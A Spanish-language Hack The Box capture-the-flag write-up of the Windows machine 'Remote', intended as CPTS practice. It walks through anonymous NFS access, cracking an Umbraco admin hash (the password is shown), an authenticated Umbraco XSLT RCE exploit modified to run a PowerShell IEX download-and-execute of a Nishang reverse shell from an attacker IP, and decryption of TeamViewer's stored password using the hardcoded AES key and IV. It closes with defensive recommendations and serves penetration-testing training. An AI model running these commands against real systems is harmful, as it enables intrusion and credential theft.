# Remote — Hack The Box (práctica CPTS)

**Plataforma:** Hack The Box
**Dificultad:** 🟢 Fácil
**SO:** Windows
**Certificación:** Práctica adicional para el CPTS (Certified Penetration Testing Specialist)
**Fecha de resolución:** 2026
**Técnicas:** NFS anónimo · Base de datos Umbraco CMS (`Umbraco.sdf`) filtrada · Cracking de hash SHA1 (John) · Umbraco CMS 7.12.4 Authenticated RCE · Reverse shell (Nishang) · TeamViewer — descifrado AES de contraseña almacenada → Administrator
**Idioma:** Español — [🇬🇧 English version](./Remote_Writeup_EN.md)

---

## Índice
1. [Reconocimiento](#1-reconocimiento)
2. [Enumeración](#2-enumeración)
3. [Acceso inicial](#3-acceso-inicial)
4. [Obtención de shell](#4-obtención-de-shell)
   - [Escalada de privilegios](#escalada-de-privilegios)
5. [Post-explotación y flags](#5-post-explotación-y-flags)
6. [Lección aprendida](#6-lección-aprendida)
7. [Glosario de herramientas y comandos](#7-glosario-de-herramientas-y-comandos)
8. [Flujo de ataque](#8-flujo-de-ataque)

---

## 1. Reconocimiento

```bash
ping -c 1 10.129.230.172
```

> 🛠️ **`ping`** — comprueba disponibilidad del host por ICMP. TTL **127** → sistema **Windows**.

![](Imagenes/01-ping.png)

Escaneo completo de puertos TCP:

```bash
nmap -sS -Pn -vvv --min-rate 5000 --open -n -p- -oN AllPorts 10.129.230.172
```

> 🛠️ **`nmap -sS -Pn -vvv --min-rate 5000 --open -n -p-`** — escaneo SYN de los 65535 puertos: `-sS` (sigiloso, no completa el handshake TCP), `-Pn` (no usa ping previo, asume el host vivo), `--min-rate 5000` (fuerza un envío mínimo de paquetes por segundo), `--open` (solo puertos abiertos), `-n` (sin resolución DNS, más rápido).

![](Imagenes/02-nmap-allports.png)

```bash
enum-nmap AllPorts
```

> 🛠️ **`enum-nmap`** — script propio que resume la salida de Nmap: IP, TTL, SO estimado y lista de puertos lista para el siguiente `-p`.

![](Imagenes/03-enum-nmap-herramienta-propia.png)

> 💡 16 puertos abiertos: **21 (FTP), 80 (HTTP), 111 (rpcbind), 135/139/445 (SMB/RPC), 2049 (NFS), 5985/47001 (WinRM)** y varios puertos RPC dinámicos.

Escaneo de versión y scripts por defecto sobre los puertos detectados:

```bash
nmap -sS -Pn -sCV -T5 -n -p21,80,111,135,139,445,2049,5985,47001,49664,49665,49666,49667,49678,49679,49680 -oN Ports 10.129.230.172
```

> 🛠️ **`-sCV`** combina `-sC` (scripts por defecto de Nmap, los más seguros/útiles de su categoría) con `-sV` (detección de versión de servicio). `-T5` acelera el *timing* del escaneo.

![](Imagenes/04-nmap-version-servicios.png)

```
21/tcp   open  ftp     Microsoft ftpd
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
80/tcp   open  http    Microsoft HTTPAPI httpd 2.0
|_http-title: Home - Acme Widgets
111/tcp  open  rpcbind
2049/tcp open  nfs
```

> 💡 El script `ftp-anon` de Nmap confirma que el servidor FTP **admite login anónimo**. Y, más inusual aún en un host Windows: el puerto **2049 (NFS)** está abierto — un protocolo de compartición de ficheros nativo de Unix/Linux, no de Windows, lo que sugiere un servicio añadido manualmente (quizá para distribuir backups) y, por tanto, potencialmente mal configurado.

## 2. Enumeración — usuarios válidos y BloodHound

```
http://10.129.230.172
```

![](Imagenes/05-acme-widgets-home.png)

Explorando la web (sitio ficticio "Acme Widgets"), en la sección de contacto encontramos un enlace a un panel de login:

![](Imagenes/06-umbraco-login-page.png)

> 💡 El panel corresponde a **Umbraco CMS** (confirmado también por la huella de tecnologías del navegador, tipo Wappalyzer) — un gestor de contenidos .NET/ASP.NET. Lo anotamos para usarlo más adelante, ya que de momento no tenemos credenciales.

### ¿Por qué probar NFS aquí?

El puerto 2049 abierto nos hizo sospechar que podría haber un recurso compartido relacionado con el sitio web (backups, despliegue, etc.). **NFS (Network File System)** permite "exportar" directorios de un servidor para que otros hosts los monten como si fueran locales — y, igual que ocurre con SMB, un export mal configurado puede ser accesible sin ninguna autenticación.

```bash
showmount -e 10.129.230.172
```

> 🛠️ **`showmount -e <IP>`** — consulta al servicio NFS qué directorios ("exports") ofrece públicamente un host, sin necesidad de montarlos primero.

![](Imagenes/07-showmount-nfs-export.png)

```
Export list for 10.129.230.172:
/site_backups (everyone)
```

> 💡 El export `/site_backups` está marcado como accesible para **`everyone`** — sin restricción de IP ni de usuario. Es, en la práctica, un recurso de lectura pública.

Montamos el export:

```bash
sudo mkdir /mnt/htb_remote
sudo mount -t nfs 10.129.230.172:/site_backups /mnt/htb_remote -o nolock
```

> 🛠️ **`mount -t nfs <host>:<export> <punto_de_montaje> -o nolock`** — monta un recurso NFS remoto como si fuera un directorio local. `-o nolock` desactiva el bloqueo de ficheros NLM, útil cuando el cliente/servidor no lo soportan correctamente (frecuente al montar NFS de un host Windows).

![](Imagenes/08-mkdir-mnt-htb-remote.png)
![](Imagenes/09-mount-nfs-site-backups.png)

```bash
ls -la
```

![](Imagenes/10-ls-la-webroot-app-data.png)

El contenido es la **raíz web completa** del sitio Umbraco (`App_Browsers`, `bin`, `Config`, `Umbraco`, `Umbraco_Client`, `Views`...) — incluida la carpeta **`App_Data`**, donde Umbraco almacena su base de datos local por defecto.

### Minando la base de datos local del CMS

```bash
cd App_Data
ls
cat Umbraco.sdf
strings Umbraco.sdf > credentials
```

> 🛠️ **`Umbraco.sdf`** es un fichero de base de datos **SQL Server Compact (SQL CE)** — el motor embebido que Umbraco usa por defecto cuando no hay un SQL Server completo configurado. Es un formato binario: `cat` solo muestra ruido ilegible.
>
> 🛠️ **`strings <fichero>`** — extrae del fichero binario **todas las secuencias de caracteres imprimibles** de longitud mínima, ignorando el resto de bytes no textuales. Es la herramienta por excelencia para "pescar" texto plano (contraseñas, rutas, cadenas de conexión...) dentro de cualquier formato binario, sin necesidad de entender su estructura interna.

![](Imagenes/11-cd-app-data-strings-umbraco-sdf.png)

![](Imagenes/12-strings-umbraco-sdf-hashes.png)

Entre el ruido binario de la base de datos aparecen registros de usuario reconocibles, con su email, algoritmo de hash y el hash de contraseña:

```
admin   admin@htb.local   {"hashAlgorithm":"SHA1"}   <hash>
smith   smith@htb.local   {"hashAlgorithm":"HMACSHA256"}   <hash>
ssmith  ssmith@htb.local  {"hashAlgorithm":"HMACSHA256"}   <hash>
```

> 💡 Tres cuentas distintas, con **dos algoritmos de hash diferentes**: `admin` usa SHA1 (sin sal visible en este volcado), mientras que `smith`/`ssmith` usan HMAC-SHA256 — mucho más costoso de atacar por fuerza bruta. El hash más débil es, casi siempre, el punto de entrada.

## 3. Acceso inicial — cracking del hash de admin

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

> 🛠️ **`john --wordlist=<diccionario> <fichero_hash>`** — ataque de diccionario con **John the Ripper**: prueba cada palabra del fichero (aquí, `rockyou.txt`, la wordlist filtrada más usada en CTF/pentesting) contra el hash, detectando automáticamente el tipo de hash a partir de su formato.

![](Imagenes/13-john-crack-admin-hash-rockyou.png)

```
baconandcheese
```

```
admin@htb.local:baconandcheese
```

![](Imagenes/14-credenciales-admin-baconandcheese.png)

Iniciamos sesión en el panel de administración de Umbraco (`/umbraco`) con esa credencial — funciona. Desde la sección de gestión de usuarios confirmamos que `admin` pertenece al grupo **Administrators** (con acceso a "Sensitive data"):

> 🛠️ **Panel `/umbraco`** — backend de administración del CMS, desde donde se gestionan usuarios, contenido, plantillas y (relevante para el siguiente paso) paquetes/plantillas con código ejecutable.

![](Imagenes/15-umbraco-user-management-admin-ssmith.png)

## 4. Obtención de shell

```bash
searchsploit umbraco
```

> 🛠️ **`searchsploit <término>`** — busca en la base de datos local de Exploit-DB exploits relacionados con el software indicado.

![](Imagenes/16-searchsploit-umbraco.png)

La versión del CMS (7.x) corresponde a un exploit de **ejecución remota de comandos autenticada**:

```bash
searchsploit -m aspx/webapps/46153.py
```

> 🛠️ **`searchsploit -m <ruta>`** — copia (`mirror`) el exploit indicado desde la base de datos local al directorio de trabajo actual, listo para editar y ejecutar.

![](Imagenes/17-searchsploit-copy-exploit-46153.png)

```python
# Exploit Title: Umbraco CMS - Remote Code Execution by authenticated administrators
payload = '<?xml version="1.0"?><xsl:stylesheet version="1.0" \
xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:msxsl="urn:schemas-microsoft-com:xslt" \
xmlns:csharp_user="http://csharp.mycompany.com/mynamespace">\
<msxsl:script language="C#" implements-prefix="csharp_user">public string xml() \
{ string cmd = ""; System.Diagnostics.Process proc = new System.Diagnostics.Process();\
 proc.StartInfo.FileName = "calc.exe"; proc.StartInfo.Arguments = cmd;\
 proc.StartInfo.UseShellExecute = false; proc.StartInfo.RedirectStandardOutput = true; \
 proc.Start(); string output = proc.StandardOutput.ReadToEnd(); return output; } \
 </msxsl:script><xsl:template match="/"> <xsl:value-of select="csharp_user:xml()"/>\
 </xsl:template> </xsl:stylesheet> ';

login = "XXXX"; password="XXXX"; host = "XXXX";
```

![](Imagenes/18-exploit-umbraco-rce-payload-template.png)

### ¿Qué es esta vulnerabilidad y por qué funciona?

Umbraco permite a un administrador autenticado subir y ejecutar **plantillas XSLT**, un lenguaje de transformación de XML. Su motor en .NET soporta una extensión propietaria, **`<msxsl:script>`**, que permite **embeber y ejecutar código C# arbitrario** dentro de la propia plantilla — una funcionalidad legítima pensada para lógica de transformación avanzada, pero que de facto es **ejecución de código server-side** disponible para cualquier administrador. El exploit automatiza: autenticarse, inyectar una plantilla con este payload y forzar su evaluación. El PoC público lanza `calc.exe`; para una explotación real hace falta sustituirlo por algo que nos dé acceso.

Preparamos una reverse shell de PowerShell usando el framework **Nishang**:

```bash
wget https://raw.githubusercontent.com/samratashok/nishang/refs/heads/master/Shells/Invoke-PowerShellTcp.ps1
mv Invoke-PowerShellTcp.ps1 PS1.ps1
```

> 🛠️ **Nishang** — colección de scripts PowerShell ofensivos. `Invoke-PowerShellTcp` abre una sesión PowerShell interactiva contra un listener TCP remoto (reverse shell) o local (bind shell).

![](Imagenes/19-wget-nishang-invoke-powershelltcp.png)
![](Imagenes/20-mv-invoke-powershelltcp-ps1.png)

```bash
nano PS1.ps1
```

> 🛠️ El script define la función `Invoke-PowerShellTcp` pero no la invoca por sí solo — hay que añadir una línea al final que la llame con nuestros parámetros.

![](Imagenes/21-nano-ps1-sinopsis.png)

Añadimos al final del fichero:

```
Invoke-PowerShellTcp -Reverse -IPAddress 10.10.15.31 -Port 4444
```

![](Imagenes/22-ps1-linea-reverse-ip-port.png)

Servimos el script por HTTP y abrimos el listener que recibirá la shell:

```bash
python3 -m http.server 8080
```

> 🛠️ **`python3 -m http.server <puerto>`** — levanta un servidor HTTP mínimo sirviendo el directorio actual; permite que la víctima descargue el script con `IEX(New-Object Net.WebClient).downloadString(...)` sin necesidad de SMB ni FTP.

![](Imagenes/23-python3-http-server-8080.png)

```bash
nc -lvnp 4444
```

> 🛠️ **`nc -lvnp <puerto>`** — `netcat` en modo escucha (`-l`), verboso (`-v`), sin resolución DNS (`-n`), en el puerto indicado (`-p`). Es el listener que recibirá la conexión entrante de la reverse shell.

![](Imagenes/24-nc-listener-4444.png)

Modificamos el payload del exploit: en vez de lanzar `calc.exe`, el comando descarga y ejecuta en memoria nuestro script vía PowerShell (sin tocar disco), y rellenamos las credenciales válidas:

```
cmd = "/c powershell IEX(New-Object Net.WebClient).downloadString('http://10.10.15.31:8080/PS1.ps1')"
login = "admin@htb.local"; password="baconandcheese"; host = "http://10.129.230.172";
```

> 🛠️ **`IEX(New-Object Net.WebClient).downloadString(url)`** (*Invoke-Expression*) — descarga el contenido de una URL como texto y lo **ejecuta directamente en memoria** como código PowerShell, sin escribir ningún fichero en disco — una técnica clásica de *fileless execution* para evadir controles basados en ficheros.

![](Imagenes/25-exploit-payload-modificado-powershell-iex.png)

```bash
python3 46153.py
```

El servidor HTTP registra la petición del `.ps1` y el listener recibe la conexión:

![](Imagenes/26-shell-remote-dollar-obtenida.png)

```
Windows PowerShell running as user REMOTE$ on REMOTE
```

> 💡 La shell llega como **`REMOTE$`** — con el símbolo `$` al final, la notación típica de una **cuenta de máquina/servicio** en Windows, en este caso la identidad con la que corre el proceso del servidor web (IIS / `w3wp.exe`), no una cuenta de usuario interactiva real.

## Escalada de privilegios

```
dir C:\Users
cd Public\Desktop
dir
```

> 🛠️ El primer paso tras cualquier shell nueva: revisar qué usuarios existen y qué hay accesible en sus escritorios/perfiles.

![](Imagenes/27-dir-users-public-desktop-user-txt.png)

En `C:\Users\Public\Desktop` encontramos `user.txt` junto a un acceso directo (`.lnk`) a **TeamViewer 7**.

> 💡 Un acceso directo a software de acceso remoto en un escritorio compartido es una pista fuerte: ese software suele guardar credenciales (de sesión o de acceso no supervisado) en algún sitio recuperable — vale la pena comprobarlo.

```bash
locate teamviewer | grep metasploit
```

> 🛠️ **`locate`** — búsqueda rápida de ficheros por nombre usando una base de datos indexada (`mlocate`), mucho más rápida que `find` para localizar scripts o módulos ya instalados en el propio Kali.

![](Imagenes/28-locate-teamviewer-metasploit.png)

Metasploit incluye un módulo dedicado exactamente a esto: `post/windows/gather/credentials/teamviewer_passwords.rb`.

![](Imagenes/29-teamviewer-passwords-rb-modulo.png)

```ruby
def app_list
  keys = [
    'HKLM\SOFTWARE\WOW6432Node\TeamViewer\Version7',
    'HKLM\SOFTWARE\WOW6432Node\TeamViewer\Version8',
    ...
  ]
```

> 💡 El propio código fuente del módulo documenta en qué claves del registro TeamViewer guarda históricamente sus credenciales cifradas, según la versión instalada.

![](Imagenes/30-app-list-claves-registro-teamviewer.png)

### ¿Qué es `SecurityPasswordAES` y por qué es recuperable?

TeamViewer (en sus versiones antiguas, como la 7 de este caso) cifra la contraseña de acceso remoto no supervisado con **AES-128-CBC** y la guarda en el valor de registro **`SecurityPasswordAES`**. El problema de fondo: esa versión usa una **clave e IV (vector de inicialización) fijos, hardcodeados directamente en el binario de la aplicación** — es decir, **idénticos en cualquier instalación** de esa misma versión de TeamViewer en el mundo. El propio módulo de Metasploit los documenta en texto plano:

```ruby
key = "\x06\x02\x00\x00\x00\xa4\x00\x00\x52\x53\x41\x31\x00\x04\x00\x00"
iv  = "\x01\x00\x01\x00\x67\x24\x4F\x43\x6E\x67\x62\xF2\x5E\xA8\xD7\x04"
aes = OpenSSL::Cipher.new('AES-128-CBC')
```

> 🛠️ **AES-128-CBC** — cifrado simétrico por bloques; su seguridad depende por completo de mantener la **clave** en secreto. Si la clave es pública (como aquí, embebida en un binario distribuido a todo el mundo), el cifrado deja de aportar ninguna protección real, por fuerte que sea el algoritmo.

![](Imagenes/31-key-iv-aes-hardcodeados.png)

Extraemos el valor cifrado directamente desde el registro de la máquina comprometida:

```powershell
(Get-ItemProperty HKLM:\SOFTWARE\WOW6432Node\TeamViewer\Version7).SecurityPasswordAES
```

> 🛠️ **`Get-ItemProperty`** — cmdlet de PowerShell para leer valores del registro de Windows; aquí devuelve el array de bytes cifrado tal cual está almacenado.

![](Imagenes/32-get-itemproperty-securitypasswordaes.png)

Con esos bytes, más la clave y el IV ya conocidos, descifrado AES-128-CBC (por ejemplo, con CyberChef):

> 🛠️ **CyberChef** — herramienta web de "recetas" para transformar datos (codificar/decodificar, cifrar/descifrar, convertir formatos...) de forma visual, sin escribir código. Aquí se usa la receta "AES Decrypt" con la clave e IV del módulo de Metasploit y los bytes extraídos del registro como entrada.

![](Imagenes/33-cyberchef-decrypt-aes-r3m0te.png)

> 🔒 La contraseña en claro resultante no se publica en este writeup a propósito, para no regalar la respuesta a quien esté practicando esta misma máquina — el procedimiento completo para obtenerla queda documentado arriba.

Validamos la credencial recuperada contra el servicio WinRM:

```bash
crackmapexec winrm 10.129.230.172 -u 'Administrator' -p '<contraseña descifrada>'
```

> 🛠️ **`crackmapexec winrm -u -p`** — valida un par usuario/contraseña contra el servicio WinRM (5985/tcp) sin necesidad de abrir una sesión completa; `(Pwn3d!)` indica que, además de válida, la cuenta tiene privilegios administrativos en el host.

![](Imagenes/34-crackmapexec-winrm-administrator-pwn3d.png)

```bash
evil-winrm -u 'administrator' -p '<contraseña descifrada>' -i 10.129.230.172
```

![](Imagenes/35-evil-winrm-login-administrator.png)

## 5. Post-explotación y flags

```
cd C:\Users\Administrator\Desktop
dir
```

![](Imagenes/36-root-txt-desktop-administrator.png)

Shell de Administrator confirmada en el host — compromiso total acreditado.

> 🔒 El contenido exacto de `user.txt` y `root.txt` no se publica en este writeup a propósito, para no regalar la respuesta a quien esté practicando esta misma máquina — el camino completo hasta cada uno queda documentado en las secciones §4 y §5.

## 6. Lección aprendida

| Vulnerabilidad | Dónde | Impacto |
|----------------|-------|---------|
| Export NFS `/site_backups` accesible sin autenticación ni restricción de host (`everyone`) | Puerto 2049 | Lectura completa de la raíz web, incluida la base de datos del CMS |
| Base de datos de aplicación (`Umbraco.sdf`) con hashes de usuario alcanzable desde el backup NFS | `App_Data` | Permite extraer y crackear credenciales offline sin tocar el servicio web ni generar logs de autenticación fallida |
| Hash de contraseña SHA1 sin coste computacional, crackeable con diccionario común | Cuenta `admin` | Acceso administrativo completo al CMS |
| Funcionalidad legítima de plantillas XSLT con extensiones de código (`msxsl:script`) disponible para administradores | Umbraco CMS 7.12.4 | Ejecución remota de comandos autenticada |
| Contraseña de TeamViewer cifrada con clave/IV fijos y públicos, idénticos en todas las instalaciones de esa versión | Registro de Windows, `TeamViewer\Version7` | Cualquier atacante con acceso de lectura al registro recupera la contraseña en texto claro |

## Recomendaciones defensivas

- Restringir los exports NFS a hosts concretos mediante su lista de control de acceso — nunca dejar `everyone`; y, en general, no exponer copias de seguridad completas de una aplicación en un recurso de red sin autenticación.
- Mantener el CMS (Umbraco u otro) actualizado, y restringir o deshabilitar funcionalidades de plantillas con ejecución de código arbitrario salvo que sean estrictamente necesarias.
- Nunca reutilizar contraseñas débiles para cuentas administrativas; aplicar políticas de complejidad, además de migrar hashes antiguos (SHA1 sin sal) a algoritmos modernos con coste computacional (bcrypt, Argon2).
- Desinstalar software de acceso remoto (TeamViewer u otro) cuando ya no se necesite, y mantenerlo siempre actualizado — una versión antigua con cifrado de clave fija equivale, en la práctica, a una contraseña en texto claro para cualquiera con acceso local de lectura al registro.

## 7. Glosario de herramientas y comandos

| Herramienta / comando | Para qué sirve |
|------------------------|-----------------|
| `ping` / `nmap` | Descubrimiento de host y enumeración de puertos/servicios |
| `enum-nmap` | Script propio que resume la salida de Nmap |
| `showmount -e` | Lista los exports NFS que ofrece públicamente un host |
| `mount -t nfs ... -o nolock` | Monta un export NFS remoto como directorio local |
| **`strings`** | Extrae cadenas de texto imprimibles de un fichero binario — clave para pescar secretos en bases de datos embebidas |
| **Umbraco.sdf (SQL Server Compact)** | Base de datos embebida por defecto de Umbraco CMS; contiene usuarios y hashes |
| `john --wordlist` | Ataque de diccionario contra un hash con John the Ripper |
| `searchsploit` / `searchsploit -m` | Busca y copia localmente exploits de Exploit-DB |
| **`msxsl:script` (XSLT + C#)** | Extensión propietaria de Microsoft que permite ejecutar código C# embebido en una plantilla XSLT — la base del RCE de Umbraco |
| **Nishang / `Invoke-PowerShellTcp`** | Framework de scripts PowerShell ofensivos; esta función abre una reverse/bind shell interactiva |
| `python3 -m http.server` | Servidor HTTP mínimo para servir payloads a la víctima |
| `nc -lvnp` | Listener de `netcat` para recibir una reverse shell |
| **`IEX(New-Object Net.WebClient).downloadString(...)`** | Descarga y ejecuta código PowerShell en memoria, sin tocar disco (*fileless*) |
| `locate` | Búsqueda rápida de ficheros por nombre vía índice `mlocate` |
| **`SecurityPasswordAES` (TeamViewer)** | Valor de registro donde TeamViewer < 8 guarda cifrada la contraseña de acceso no supervisado |
| **AES-128-CBC con clave fija** | Cifrado simétrico que no protege nada si la clave es pública/hardcodeada — el caso de TeamViewer 7 |
| CyberChef | Herramienta web para transformar/cifrar/descifrar datos mediante "recetas" visuales |
| `crackmapexec winrm -u -p` | Valida credenciales contra WinRM y señala privilegios administrativos (`Pwn3d!`) |
| `evil-winrm` | Cliente de sesiones remotas de administración de Windows (WinRM) |

## 8. Flujo de ataque

```mermaid
flowchart TD
    A["Enumerar servicios expuestos"] --> B{"¿Hay un export NFS\naccesible sin restricciones?"}
    B -- no --> Z["Buscar otro vector"]
    B -- sí --> C["Montar el export y revisar\nsu contenido"]
    C --> D{"¿Contiene la raíz web o\narchivos de aplicación\nsensibles (ej. App_Data)?"}
    D -- no --> Z
    D -- sí --> E["Extraer texto de ficheros\nbinarios con 'strings'\n(bases de datos, configs)"]
    E --> F{"¿Aparecen hashes de\nusuario legibles?"}
    F -- no --> Z
    F -- sí --> G["Crackear el hash más débil\ncon diccionario"]
    G --> H["Autenticarse en el panel\nde administración del CMS"]
    H --> I{"¿La versión del CMS tiene un\nexploit de RCE autenticado\nconocido (searchsploit)?"}
    I -- no --> Z
    I -- sí --> J["Adaptar el payload del exploit\npara descargar y ejecutar\nuna reverse shell"]
    J --> K["Shell como cuenta de servicio\n(no administrador)"]
    K --> L{"¿Hay rastro de software de\nacceso remoto con contraseña\nguardada (ej. acceso directo\nen el escritorio)?"}
    L -- no --> M["Buscar otra vía de escalada"]
    L -- sí --> N{"¿Esa versión del software\ncifra la contraseña con una\nclave/IV FIJOS y públicos?"}
    N -- no --> M
    N -- sí --> O["Extraer el valor cifrado\ndel registro"]
    O --> P["Descifrar con la clave/IV\nconocidos (CyberChef / script)"]
    P --> Q["Contraseña en claro de una\ncuenta con privilegios altos\n→ compromiso total"]
```

> 💡 **El porqué de cada paso:** un export NFS sin restricción de host equivale a dar acceso de lectura a cualquiera que pueda llegar a ese puerto — y conviene montarlo siempre, aunque el servicio "parezca" solo de backups. Dentro de ficheros binarios de aplicación, `strings` es la primera herramienta a probar: muchos formatos de base de datos embebida guardan credenciales en texto plano entre sus páginas binarias. La vulnerabilidad de RCE en Umbraco es un buen ejemplo de cómo una funcionalidad **legítima y documentada** (ejecutar C# en plantillas) se convierte en un vector de ataque simplemente por estar disponible a un rol que no necesita ese poder. Por último, cualquier software de acceso remoto que guarde contraseñas cifradas merece revisión: si la clave de cifrado es fija y pública (como ocurrió históricamente con TeamViewer), el cifrado "fuerte" del algoritmo no aporta ninguna protección real.

---

*Escrito por [Arabot](https://github.com/Caan31) · Hack The Box · práctica CPTS · 2026*
